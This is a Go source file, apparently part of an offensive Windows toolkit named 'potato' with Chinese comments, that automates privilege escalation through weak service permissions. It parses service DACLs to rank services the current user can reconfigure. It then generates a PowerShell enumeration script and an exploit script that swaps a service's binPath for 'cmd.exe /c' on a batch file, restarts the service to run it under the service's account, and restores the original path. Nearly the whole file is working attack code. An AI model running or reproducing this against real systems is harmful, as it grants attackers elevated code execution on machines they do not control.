package potato

import (
	"encoding/base64"
	"regexp"
	"sort"
	"strconv"
	"strings"
)

// ---- 服务 ACL 滥用 ----

// ServiceEntry 是目标端枚举出来的一个服务。
type ServiceEntry struct {
	Name      string
	State     string
	StartMode string
	Account   string
	BinPath   string
	SDDL      string
}

// ServiceReport 是扫描脚本写回的完整结果。
type ServiceReport struct {
	UserSID  string
	Groups   []string
	Services []ServiceEntry
}

// ServiceRights 是当前用户对某个服务的有效权限（按服务特有的访问掩码）。
type ServiceRights struct {
	ChangeConfig bool
	Start        bool
	Stop         bool
}

// ServiceCandidate 是返回给前端的可滥用服务。
type ServiceCandidate struct {
	Name        string `json:"name"`
	State       string `json:"state"`
	StartMode   string `json:"startMode"`
	Account     string `json:"account"`
	BinPath     string `json:"binPath"`
	CanChange   bool   `json:"canChange"`
	CanStart    bool   `json:"canStart"`
	CanStop     bool   `json:"canStop"`
	Blocked     bool   `json:"blocked"`
	BlockReason string `json:"blockReason,omitempty"`
	Recommended bool   `json:"recommended"`
}

const (
	svcChangeConfig uint32 = 0x0002
	svcStart        uint32 = 0x0010
	svcStop         uint32 = 0x0020
	svcAllRights    uint32 = 0xF01FF
)

// SDDL 里的受托者别名 → 实际 SID。
var sddlTrusteeAliases = map[string]string{
	"SY": "S-1-5-18",     // LOCAL SYSTEM
	"BA": "S-1-5-32-544", // Administrators
	"BU": "S-1-5-32-545", // Users
	"IU": "S-1-5-4",      // INTERACTIVE
	"SU": "S-1-5-6",      // SERVICE
	"LS": "S-1-5-19",     // LOCAL SERVICE
	"NS": "S-1-5-20",     // NETWORK SERVICE
	"WD": "S-1-1-0",      // Everyone
	"AU": "S-1-5-11",     // Authenticated Users
	"CO": "S-1-3-0",      // CREATOR OWNER
	"AN": "S-1-5-7",      // ANONYMOUS LOGON
	"AC": "S-1-15-2-1",   // ALL APPLICATION PACKAGES
}

// 服务对象访问权限的 SDDL 缩写（每两个字母一项）。
var svcRightsPairs = map[string]uint32{
	"CC": 0x0001, "DC": svcChangeConfig, "LC": 0x0004, "SW": 0x0008,
	"RP": svcStart, "WP": svcStop, "DT": 0x0040, "LO": 0x0080,
	"CR": 0x0100, "SD": 0x10000, "RC": 0x20000, "WD": 0x40000, "WO": 0x80000,
}

var reSDDLACE = regexp.MustCompile(`\(([^()]*)\)`)

// ParseServiceRightsSDDL 解析服务 SDDL 的 DACL，返回对应访问掩码。
func ParseServiceRightsSDDL(sddl string, sids map[string]bool) uint32 {
	i := strings.Index(sddl, "D:")
	if i < 0 {
		return 0
	}
	dacl := sddl[i+2:]
	if j := strings.Index(dacl, "S:"); j >= 0 {
		dacl = dacl[:j]
	}
	var allow, deny uint32
	for _, m := range reSDDLACE.FindAllStringSubmatch(dacl, -1) {
		parts := strings.Split(m[1], ";")
		if len(parts) < 6 {
			continue
		}
		aceType := parts[0]
		flags := parts[1]
		if strings.Contains(strings.ToUpper(flags), "IO") {
			continue
		}
		var target *uint32
		switch aceType {
		case "A", "OA":
			target = &allow
		case "D", "OD":
			target = &deny
		default:
			continue
		}
		trustee := parts[len(parts)-1]
		if sid, ok := sddlTrusteeAliases[trustee]; ok {
			trustee = sid
		}
		if !sids[trustee] {
			continue
		}
		*target |= parseServiceRights(parts[2])
	}
	return allow &^ deny
}

func parseServiceRights(expr string) uint32 {
	expr = strings.TrimSpace(expr)
	if expr == "" {
		return 0
	}
	lower := strings.ToLower(expr)
	if strings.HasPrefix(lower, "0x") {
		v, err := strconv.ParseUint(lower[2:], 16, 32)
		if err != nil {
			return 0
		}
		return uint32(v)
	}
	var mask uint32
	for i := 0; i+1 < len(expr); i += 2 {
		pair := strings.ToUpper(expr[i : i+2])
		switch pair {
		case "FA", "GA":
			mask |= svcAllRights
		case "GW":
			mask |= svcChangeConfig
		case "GX":
			mask |= svcStart | svcStop | 0x0040 | 0x0100
		case "GR":
			mask |= 0x0001 | 0x0004 | 0x0008 | 0x0080 | 0x20000
		default:
			mask |= svcRightsPairs[pair]
		}
	}
	return mask
}

// EvaluateServiceRights 判断当前用户对服务是否有改配置/启动/停止权限。
func EvaluateServiceRights(sddl string, sids map[string]bool) ServiceRights {
	mask := ParseServiceRightsSDDL(sddl, sids)
	return ServiceRights{
		ChangeConfig: mask&svcChangeConfig != 0,
		Start:        mask&svcStart != 0,
		Stop:         mask&svcStop != 0,
	}
}

// ParseServiceReport 解析扫描脚本写回的文本。
func ParseServiceReport(out string) ServiceReport {
	var rep ServiceReport
	for _, line := range strings.Split(strings.ReplaceAll(out, "\r", ""), "\n") {
		line = strings.TrimSpace(line)
		switch {
		case strings.HasPrefix(line, "UID|"):
			rep.UserSID = strings.TrimSpace(strings.TrimPrefix(line, "UID|"))
		case strings.HasPrefix(line, "GRP|"):
			if sid := strings.TrimSpace(strings.TrimPrefix(line, "GRP|")); sid != "" {
				rep.Groups = append(rep.Groups, sid)
			}
		case strings.HasPrefix(line, "SVC|"):
			parts := strings.Split(strings.TrimPrefix(line, "SVC|"), "|")
			if len(parts) < 6 {
				continue
			}
			rep.Services = append(rep.Services, ServiceEntry{
				Name:      decodeReportField(parts[0]),
				State:     parts[1],
				StartMode: parts[2],
				Account:   decodeReportField(parts[3]),
				BinPath:   decodeReportField(parts[4]),
				SDDL:      parts[5],
			})
		}
	}
	return rep
}

func decodeReportField(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return ""
	}
	if b, err := base64.StdEncoding.DecodeString(s); err == nil {
		return string(b)
	}
	return s
}

// 停用会直接破坏系统/安全的服务，避免用户误选。
var blockedCriticalServices = map[string]bool{
	"rpcss": true, "dcomlaunch": true, "rpceptmapper": true, "power": true,
	"plugplay": true, "lsm": true, "samss": true, "eventlog": true,
	"gpsvc": true, "winmgmt": true, "cryptsvc": true, "mpssvc": true,
	"bfe": true, "nsi": true, "lsass": true, "wininit": true, "services": true,
}

var blockedSecurityServices = map[string]bool{
	"windefend": true, "sense": true, "wdnissvc": true,
	"securityhealthservice": true, "msmpsvc": true, "sgrmbroker": true,
}

// ServiceCandidates 过滤出可修改的服务并按易用性排序。
func ServiceCandidates(rep ServiceReport) []ServiceCandidate {
	sids := map[string]bool{"S-1-1-0": true, "S-1-5-11": true}
	if rep.UserSID != "" {
		sids[rep.UserSID] = true
	}
	for _, g := range rep.Groups {
		if g != "" {
			sids[g] = true
		}
	}
	out := make([]ServiceCandidate, 0, 32)
	for _, s := range rep.Services {
		if strings.TrimSpace(s.SDDL) == "" || s.Name == "" {
			continue
		}
		r := EvaluateServiceRights(s.SDDL, sids)
		if !r.ChangeConfig {
			continue
		}
		c := ServiceCandidate{
			Name: s.Name, State: s.State, StartMode: s.StartMode,
			Account: s.Account, BinPath: s.BinPath,
			CanChange: r.ChangeConfig, CanStart: r.Start, CanStop: r.Stop,
		}
		lower := strings.ToLower(s.Name)
		switch {
		case strings.EqualFold(s.StartMode, "Disabled"):
			c.Blocked, c.BlockReason = true, "disabled"
		case blockedSecurityServices[lower]:
			c.Blocked, c.BlockReason = true, "av"
		case blockedCriticalServices[lower]:
			c.Blocked, c.BlockReason = true, "critical"
		}
		c.Recommended = !c.Blocked && r.Start && r.Stop && strings.EqualFold(s.State, "Running")
		out = append(out, c)
	}
	sort.SliceStable(out, func(i, j int) bool {
		a, b := out[i], out[j]
		if a.Recommended != b.Recommended {
			return a.Recommended
		}
		if a.Blocked != b.Blocked {
			return !a.Blocked
		}
		ar, br := strings.EqualFold(a.State, "Running"), strings.EqualFold(b.State, "Running")
		if ar != br {
			return ar
		}
		return strings.ToLower(a.Name) < strings.ToLower(b.Name)
	})
	if len(out) > 100 {
		out = out[:100]
	}
	return out
}

// BuildServiceScanScript 生成枚举服务 DACL 的 PowerShell 脚本（ASCII）。
func BuildServiceScanScript(reportPath string) []byte {
	out := psQuote(winPath(reportPath))
	return []byte(`$ErrorActionPreference = 'SilentlyContinue'
$out = ` + out + `
$lines = New-Object System.Collections.ArrayList
try {
  $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
  [void]$lines.Add('UID|' + $id.User.Value)
  foreach ($g in $id.Groups) { [void]$lines.Add('GRP|' + $g.Value) }
} catch {}
foreach ($s in (Get-WmiObject -Class Win32_Service)) {
  try {
    $sd = ((sc.exe sdshow $s.Name) -join '')
    $n = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$s.Name))
    $a = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$s.StartName))
    $p = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$s.PathName))
    [void]$lines.Add('SVC|' + $n + '|' + [string]$s.State + '|' + [string]$s.StartMode + '|' + $a + '|' + $p + '|' + $sd)
  } catch {}
}
Set-Content -Path $out -Value $lines -Encoding Ascii
`)
}

// ServiceRunSpec 是服务 ACL 利用脚本的参数。
type ServiceRunSpec struct {
	Service      string
	BatPath      string
	WhoFile      string
	ExitFile     string
	OriginalFile string
	DoneFile     string
	LogFile      string
}

// BuildServiceRunScript 生成 PowerShell 脚本：停服务 → 改 binPath → 启动执行 →
// 恢复原 binPath → 若原本在运行则重新启动。
//
// 需要 PowerShell 3.0+（Set-Service -BinaryPathName）；脚本会先把原 binPath 写入
// OriginalFile，恢复失败时留有人工回滚依据。
func BuildServiceRunScript(spec ServiceRunSpec) []byte {
	svc := psQuote(spec.Service)
	bat := psQuote(winPath(spec.BatPath))
	who := psQuote(winPath(spec.WhoFile))
	exit := psQuote(winPath(spec.ExitFile))
	origFile := psQuote(winPath(spec.OriginalFile))
	doneFile := psQuote(winPath(spec.DoneFile))
	logFile := psQuote(winPath(spec.LogFile))
	return []byte(`$ErrorActionPreference = 'Stop'
$svc = ` + svc + `
$bat = ` + bat + `
$who = ` + who + `
$exit = ` + exit + `
$origFile = ` + origFile + `
$doneFile = ` + doneFile + `
$logFile = ` + logFile + `
function L([string]$m) { Add-Content -Path $logFile -Value $m -Encoding Ascii }
$changed = $false
$orig = ''
$was = $false
try {
  if ($PSVersionTable.PSVersion.Major -lt 3) { throw 'requires PowerShell 3.0+ (Set-Service -BinaryPathName)' }
  $w = Get-WmiObject -Class Win32_Service -Filter ("Name='" + $svc.Replace("'", "''") + "'")
  if (-not $w) { throw 'service not found' }
  $orig = [string]$w.PathName
  $was = ([string]$w.State -eq 'Running')
  if (-not $orig) { throw 'empty binPath' }
  if ([string]$w.StartMode -eq 'Disabled') { throw 'service is disabled' }
  Set-Content -Path $origFile -Value ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($orig))) -Encoding Ascii
  L ('original=' + $orig)
  L ('wasRunning=' + $was)
  $new = 'cmd.exe /c "' + $bat + '"'
  Set-Service -Name $svc -BinaryPathName $new -ErrorAction Stop
  $changed = $true
  L 'binPath changed'
  if ($was) {
    Stop-Service -Name $svc -ErrorAction Stop
    for ($i = 0; $i -lt 30; $i++) {
      $st = (Get-Service -Name $svc).Status
      if ($st -eq 'Stopped') { break }
      Start-Sleep -Seconds 1
    }
    L ('stopped=' + (Get-Service -Name $svc).Status)
  }
  try { Start-Service -Name $svc -ErrorAction Stop } catch { L ('start: ' + $_.Exception.Message) }
  for ($i = 0; $i -lt 120; $i++) {
    if (Test-Path -Path $exit) { break }
    Start-Sleep -Milliseconds 500
  }
  L ('whoFile=' + (Test-Path -Path $who))
  L ('exitFile=' + (Test-Path -Path $exit))
} catch {
  L ('error: ' + $_.Exception.Message)
} finally {
  if ($changed) {
    try { Stop-Service -Name $svc -ErrorAction SilentlyContinue } catch {}
    try {
      Set-Service -Name $svc -BinaryPathName $orig -ErrorAction Stop
      L 'restored binPath'
    } catch {
      L ('restore binPath failed: ' + $_.Exception.Message)
    }
    if ($was) {
      try {
        Start-Service -Name $svc -ErrorAction Stop
        L 'service restarted'
      } catch {
        L ('service restart failed: ' + $_.Exception.Message)
      }
    }
  }
  Set-Content -Path $doneFile -Value 'done' -Encoding Ascii
}
`)
}

func psQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

func winPath(p string) string {
	return strings.ReplaceAll(strings.TrimSpace(p), "/", `\`)
}
